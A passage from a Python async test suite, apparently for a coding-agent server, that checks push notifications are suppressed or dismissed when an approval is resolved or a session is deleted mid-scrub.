            gate_once = [True]

            async def gated_scrub(session_id: str, session: Any, text: str) -> str:
                if gate_once[0]:
                    gate_once[0] = False
                    entered.set()
                    await release.wait()
                return await real_scrub(session_id, session, text)

            monkeypatch.setattr(notif, "scrub", gated_scrub)

            # Case A: event resolves while scrub awaits.
            s1 = await db.create_session(title="Resolve race", workspace_path=str(tmp_path), model_id="m")
            await work.created(s1)
            a1 = _approval("npm test", sid=s1.id, aid="stale1", sandboxed=True)
            f1 = await agent.wait_for_approval(a1, "rs1")
            await db.create_approval(a1)
            await agent.broadcaster.broadcast(s1.id, {"type": "approval_required", "approval": a1.model_dump()})
            await entered.wait()
            await notif.on_events_resolved(["approval:stale1"], session_id=s1.id)
            release.set()
            await asyncio.sleep(0.08)

            assert not any(r["body"]["push_type"] == "alert" for r in fake.requests)
            assert s1.id not in notif._last_session_alert
            await _until(lambda: any(r["body"]["push_type"] == "background" for r in fake.requests))
            clear_payload = _decrypt_box(
                next(r for r in fake.requests if r["body"]["push_type"] == "background")["body"]["box"],
                cfg,
                phone_priv,
                dev_id,
            )
            assert "approval:stale1" in clear_payload["dismiss_ids"]
            # Resolved row stays in SQLite so it cannot fire again.
            assert await db.record_notification_event("approval:stale1", s1.id, "approval") is False
            f1.cancel()

            # Case B: session deleted while scrub awaits.
            fake.requests.clear()
            entered.clear()
            release.clear()
            gate_once[0] = True
            s2 = await db.create_session(title="Delete race", workspace_path=str(tmp_path), model_id="m")
            await work.created(s2)
            a2 = _approval("npm test", sid=s2.id, aid="ghost1", sandboxed=True)
            f2 = await agent.wait_for_approval(a2, "rs2")
            await db.create_approval(a2)
            await agent.broadcaster.broadcast(s2.id, {"type": "approval_required", "approval": a2.model_dump()})
            await entered.wait()
            await db.delete_session(s2.id)
            await notif.on_session_deleted(s2.id)
            release.set()
            await asyncio.sleep(0.08)
            assert not any(r["body"]["push_type"] == "alert" for r in fake.requests)
            f2.cancel()
        finally:
            await notif.close()
            await work.close()
